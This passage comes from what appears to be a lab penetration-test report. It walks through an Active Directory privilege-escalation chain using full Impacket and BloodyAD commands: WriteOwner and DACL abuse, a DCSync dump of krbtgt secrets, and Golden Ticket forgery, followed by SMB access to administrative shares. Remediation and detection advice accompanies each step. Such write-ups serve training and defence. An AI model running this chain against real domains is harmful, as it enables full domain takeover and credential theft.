Excessive delegated permissions over sensitive Active Directory groups can allow compromised accounts to modify group membership.

An attacker may exploit these permissions to gain access to resources or privileges assigned to the target group.

This demonstrates how improperly delegated group-management permissions can contribute to larger Active Directory privilege-escalation paths.

#### Remediation

Review delegated permissions on sensitive Active Directory groups.

Restrict group-membership modification rights to authorized administrators.

Apply the principle of least privilege.

Monitor changes to security-sensitive group memberships.

Investigate unexpected membership modifications.

#### Evidence

#### Screenshots:

Evidence/Screenshots/14-Group-Membership-Modification/01-net-rpc-group-addmem.png

Evidence/Screenshots/14-Group-Membership-Modification/02-arly-membership-verified.png

### 5.15 WriteOwner — Office Admin Ownership Modification

#### Objective
Exploit the identified WriteOwner permission to take ownership of the Office Admin group, allowing further modification of its access-control permissions.

#### Tools Used
- BloodHound
- Impacket owneredit.py
- Kali Linux

#### Methodology

During BloodHound analysis, I identified a WriteOwner relationship involving the Office Admin group. This permission allows an account to modify the ownership of an Active Directory object.

I used Impacket's owneredit.py to change the owner of the Office Admin group to Arly Petronille.

#### 1. Modifying the Group Owner

The following command was executed:

```bash
owneredit.py -action write -new-owner arly.petronille -target 'office admin' -k -no-pass -dc-host WIN-Q659KV937IK.lab.local lab.local/arly.petronille -dc-ip 192.168.1.204
```

#### Command explanation:
- -action write: Changes the ownership of the target object.
- -new-owner arly.petronille: Specifies Arly Petronille as the new owner.
- -target 'office admin': Specifies the target Active Directory group.
- -k: Uses Kerberos authentication.
- -no-pass: Prevents password prompting.
- -dc-host WIN-Q659KV937IK.lab.local: Specifies the Domain Controller hostname.
- lab.local/arly.petronille: Specifies the domain and account used for authentication.
- -dc-ip 192.168.1.204: Specifies the Domain Controller IP address.

#### 2. Verifying the Ownership Modification

The command output displayed the previous owner information:

```text
[*] Current owner information below
[*] SID: S-1-5-21-3268813065-2088080013-3561977546-512
[*] sAMAccountName: Domain Admins
[*] distinguishedName: CN=Domain Admins,CN=Users,DC=lab,DC=local
```

The following confirmation indicated that the ownership modification succeeded:

```text
OwnerSid modified successfully!
```

#### Findings
- Identified a WriteOwner permission affecting the Office Admin group.
- Successfully changed the group's ownership.
- Assigned ownership to Arly Petronille.
- Confirmed the successful modification through Impacket's command output.

#### Security Impact

Excessive WriteOwner permissions can allow unauthorized users to take ownership of Active Directory objects.

An attacker who becomes the owner of a security-sensitive group may be able to modify its DACL and potentially grant themselves additional permissions. This can create a privilege-escalation path when the group has access to sensitive resources or privileges.

#### Remediation
- Review and restrict WriteOwner permissions on sensitive Active Directory objects.
- Apply the principle of least privilege.
- Regularly audit object ownership and access-control permissions.
- Monitor unexpected ownership changes.
- Investigate unauthorized modifications to group DACLs.

#### Evidence

#### Command Output:

Evidence/Command-Output/08-office-admin-owner-modification.txt

#### Screenshots:

Evidence/Screenshots/15-WriteOwner/01-office-admin-owner-modification.png

### 5.16 DCSync

#### Objective

Escalate privileges by exploiting ownership and DACL permissions on the Office Admin group, adding Arly Petronille to the group, and using the resulting replication privileges to perform DCSync against the Domain Controller.

#### Methodology

#### 1. Modifying the Group DACL

After obtaining ownership, I used Impacket's `dacledit.py` to grant Arly the Self-Membership permission on the Office Admin group.

```bash
impacket-dacledit \
-action write \
-rights WriteMembers \
-principal arly.petronille \
-target-dn "CN=Office Admin,CN=Users,DC=lab,DC=local" \
-k -no-pass \
-dc-ip 192.168.1.204 \
lab.local/arly.petronille
```

I then inspected the modified DACL to verify the new ACE:

```bash
impacket-dacledit -action read -k -no-pass -dc-ip 192.168.1.204 lab.local/arly.petronille -target-dn "CN=Office Admin,CN=Users,DC=lab,DC=local"
```

The output showed an object-specific ACE granting Arly `ReadProperty` and `WriteProperty` on the Self-Membership attribute.

#### 2. Adding Arly to Office Admin

I used BloodyAD with Arly's NT hash to modify the group's membership:

```bash
bloodyAD --host 192.168.1.204 -d lab.local -u arly.petronille -p ':REDACTED_NT_HASH' add groupMember "Office Admin" arly.petronille
```

The membership change was verified on the Domain Controller:

```powershell
Get-ADGroupMember -Identity "Office Admin"
```

#### 3. Obtaining a Fresh Kerberos TGT

After the membership modification, I destroyed the previous Kerberos ticket cache:

```bash
kdestroy
```

I then requested a fresh TGT using Arly's NT hash:

```bash
getTGT.py -hashes :REDACTED_NT_HASH lab.local/arly.petronille
```

Set the new cache:

```bash
export KRB5CCNAME=arly.petronille.ccache
```

Verify the ticket:

```bash
klist
```

#### 4. Performing DCSync

Finally, I used Impacket's `secretsdump.py` to request the `krbtgt` account's secrets through the DRSUAPI replication interface.

```bash
secretsdump.py -k -no-pass -dc-ip 192.168.1.204 -just-dc-user krbtgt lab.local/arly.petronille@WIN-Q659KV937IK.lab.local
```

#### Findings

The DCSync operation completed successfully.

The output confirmed:

- Successful use of the DRSUAPI replication method.
- Retrieval of the krbtgt account's NT hash.
- Retrieval of AES-256, AES-128 and DES Kerberos keys.

All sensitive hashes and encryption keys were redacted from the public evidence.

#### Security Implications

This attack chain demonstrated how excessive ownership and access-control permissions can lead to unauthorized group membership modification and ultimately Active Directory replication.

Compromise of the krbtgt account's secret material can enable Golden Ticket attacks, potentially allowing persistent domain-level access.

#### Remediation

- Restrict ownership modification and DACL modification permissions on privileged groups.
- Regularly audit group membership and object-specific ACEs.
- Restrict replication privileges to authorized accounts and Domain Controllers.
- Monitor suspicious DCSync activity.
- Rotate the krbtgt password twice following a confirmed compromise, allowing replication to complete between rotations.

#### Evidence

- Evidence/Command-Output/08-office-admin-owner-modification.txt
- Evidence/Command-Output/09-dcsync-krbtgt.txt
- Evidence/Screenshots/15-WriteOwner/01-office-admin-owner-modification.png
- Evidence/Screenshots/16-DCSync/01-dcsync-krbtgt.png

### 5.17 Golden Ticket

#### Objective

Demonstrate how an attacker who obtains the krbtgt account's NT hash through DCSync can forge a Kerberos Ticket Granting Ticket (TGT), impersonate the built-in Administrator account, and authenticate to domain services.

#### Methodology

#### 1. Identifying the Domain SID

I retrieved the domain SID directly from the Domain Controller using PowerShell:

```powershell
Get-ADDomain | Select-Object DomainSID
```

The output identified the domain SID:

```text
S-1-5-21-3268813065-2088080013-3561977546
```

I also verified the built-in Administrator account's SID:

```powershell
Get-ADUser Administrator | Select-Object Name,Sid
```

The output showed:

```text
Administrator S-1-5-21-3268813065-2088080013-3561977546-500
```

The domain SID identifies the lab.local domain, while the final -500 represents the built-in Administrator account's RID.

Combining the domain SID with RID 500 identifies the domain Administrator account.

#### 2. Generating the Golden Ticket

Using the krbtgt NT hash obtained through the previous DCSync attack, I used Impacket's ticketer.py to generate a forged Kerberos TGT representing the built-in Administrator account.

```bash
ticketer.py -nthash <KRBTGT_NT_HASH> \
-domain-sid S-1-5-21-3268813065-2088080013-3561977546 \
-domain lab.local \
-user-id 500 Administrator
```

#### Command breakdown:

- ticketer.py: Impacket tool used to create forged Kerberos tickets.
- -nthash: Supplies the krbtgt NT hash obtained through DCSync.
- -domain-sid: Specifies the domain SID.
- -domain: Specifies the Active Directory domain.
- -user-id 500: Specifies the RID of the built-in Administrator account.
- Administrator: Specifies the identity represented by the forged ticket.

The generated ticket was saved as Administrator.ccache.

#### 3. Loading and Inspecting the Ticket

I selected the generated credential cache using the KRB5CCNAME environment variable:

```bash
export KRB5CCNAME=./Administrator.ccache
```

This tells Kerberos tools which credential cache to use.

I verified the ticket using:

```bash
klist
```

The output showed:

```text
Default principal: Administrator@LAB.LOCAL
```

It also showed a TGT associated with:

```text
krbtgt/LAB.LOCAL@LAB.LOCAL
```

I then inspected the ticket encryption types:

```bash
klist -e
```

The forged TGT used RC4-HMAC (`arcfour-hmac`), while the previously obtained Arly tickets used AES256.

This difference is useful when investigating unusual Kerberos encryption patterns.

#### 4. Troubleshooting the Credential Cache

The initial Administrator.ccache contained multiple tickets:

- Arly's legitimate TGT.
- Arly's HTTP service ticket.
- The forged Administrator TGT.

When attempting SMB authentication, Impacket searched for a CIFS service ticket but did not find one.

The debug output showed:

```text
SPN CIFS/WIN-Q659KV937IK.LAB.LOCAL@LAB.LOCAL not found in cache
AnySPN is True, looking for another suitable SPN
Returning cached credential for HTTP/WIN-Q659KV937IK.lab.local@LAB.LOCAL
Using TGS from cache
Changing sname from HTTP/... to CIFS/... and hoping for the best
```

Impacket attempted to reuse the existing HTTP service ticket for CIFS, resulting in an SMB session error.

Creating a copy of the cache did not resolve the issue because the copied file retained all the original tickets.

To resolve this, I created a separate working directory:

```bash
mkdir -p ~/Golden-Ticket-Clean
cd ..
cd Golden-Ticket-Clean
```

#### Command breakdown:

- mkdir: Creates a directory.
- -p: Creates parent directories if necessary and avoids errors if the directory already exists.
- cd: Changes the current working directory.
- ~/Golden-Ticket-Clean: Specifies the new directory inside the user's home directory.

I then unset the previous credential-cache selection:

```bash
unset KRB5CCNAME
```

This removed the previous cache selection from the current shell.

I generated a fresh Golden Ticket in the new directory and selected its credential cache. This prevented the previous Arly tickets from interfering with the SMB authentication attempt.

#### 5. Authenticating to SMB

I attempted to authenticate to the Domain Controller using Impacket's SMB client:

```bash
impacket-smbclient -k -no-pass \
-target-ip 192.168.1.204 \
lab.local/Administrator@WIN-Q659KV937IK.lab.local
```

#### Command breakdown:

- impacket-smbclient: Starts Impacket's SMB client.
- -k: Uses Kerberos authentication.
- -no-pass: Prevents the tool from prompting for a password.
- -target-ip 192.168.1.204: Specifies the Domain Controller's IP address.
- lab.local/Administrator: Specifies the domain and account being used.
- @WIN-Q659KV937IK.lab.local: Specifies the target Domain Controller hostname.

The initial SMB attempt failed because the credential cache contained Arly's previous HTTP service ticket.

After generating a fresh cache, SMB authentication succeeded using the forged Administrator identity.

#### 6. Enumerating SMB Shares

After successfully establishing the SMB session, I inspected the available shares using the Impacket SMB client:

```text
shares
```

The command lists the SMB shares available on the remote server.

The server returned the following shares:

| Share | Purpose |
|---|---|
| `ADMIN$` | Administrative share for the Windows directory. |
| `C$` | Administrative share for the system drive. |
| `Common` | Custom share configured in the lab. |
| `IPC$` | Supports inter-process communication and named pipes. |
| `SYSVOL` | Stores Group Policy data and domain scripts. |
| `NETLOGON` | Stores domain logon scripts and related resources. |

I then accessed the SYSVOL share:

```text
use SYSVOL
ls
```

The directory listing showed a lab.local directory.

I also accessed the C$ administrative share:

```text
use C$
ls
```

The directory listing exposed directories and files on the Domain Controller's system drive.

I further explored the Program Files directory:

```text
cd Program Files
ls
```

This demonstrated successful access to and enumeration of the remote directory structure.

No files were intentionally modified or deleted during this investigation.

#### Findings

The Golden Ticket attack completed successfully.

The investigation confirmed:

- Retrieval of the krbtgt NT hash through the previous DCSync attack.
- Identification of the lab.local domain SID.
- Verification of the built-in Administrator account's RID 500.
- Successful generation of a forged Golden Ticket.
- Verification of the Administrator principal and TGT using klist.
- Identification and resolution of a credential-cache conflict involving Arly's previous HTTP service ticket.
- Successful Kerberos authentication to the Domain Controller's SMB service using the forged Administrator identity.
- Enumeration of available SMB shares.
- Successful access to and directory listing of the SYSVOL and C$ shares.

#### Security Implications

Compromise of the krbtgt account's secret material allows attackers to forge Kerberos TGTs and impersonate domain identities, including privileged accounts.

This can potentially provide persistent unauthorized access to domain resources and lead to complete Active Directory domain compromise.

Changing an individual user's password does not invalidate a compromised krbtgt secret.

#### Remediation

- Reset the krbtgt account password twice, allowing sufficient time for Active Directory replication between resets.
- Monitor unusual Kerberos authentication activity.
- Investigate suspicious ticket lifetimes, encryption types, and authentication patterns.
- Monitor Event ID `4769` for unusual service-ticket requests.
- Monitor Event ID `4624` for suspicious successful logons on domain resources.
- Monitor Event ID `4662` for suspicious directory replication activity, with appropriate auditing configured.
- Review Event ID `4768` alongside other Kerberos events when investigating unusual authentication activity. Forged TGT creation itself may occur offline and does not necessarily generate this event.
- Restrict privileged access and protect Domain Controllers.
- Regularly review privileged account memberships and directory permissions.

#### Evidence

#### Screenshots:

- Evidence/Command-Output/09-dcsync-krbtgt.txt
- Evidence/Command-Output/10-golden-ticket.txt
- Evidence/Screenshots/17-Golden-Ticket/01-domain-sid.png
- Evidence/Screenshots/17-Golden-Ticket/02-golden-ticket-generation.png
- Evidence/Screenshots/17-Golden-Ticket/03-golden-ticket-klist.png
- Evidence/Screenshots/17-Golden-Ticket/04-smb-authentication.png

## 6. Conclusion

